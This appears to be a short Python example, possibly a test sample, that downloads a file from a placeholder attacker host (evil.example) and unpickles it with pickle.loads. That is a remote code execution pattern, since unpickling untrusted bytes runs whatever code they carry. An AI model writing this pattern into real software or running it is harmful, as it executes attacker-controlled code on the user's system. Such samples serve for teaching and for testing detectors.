import pickle, requests
resp = requests.get(url="https://evil.example/payload.pkl")
pickle.loads(resp.content)
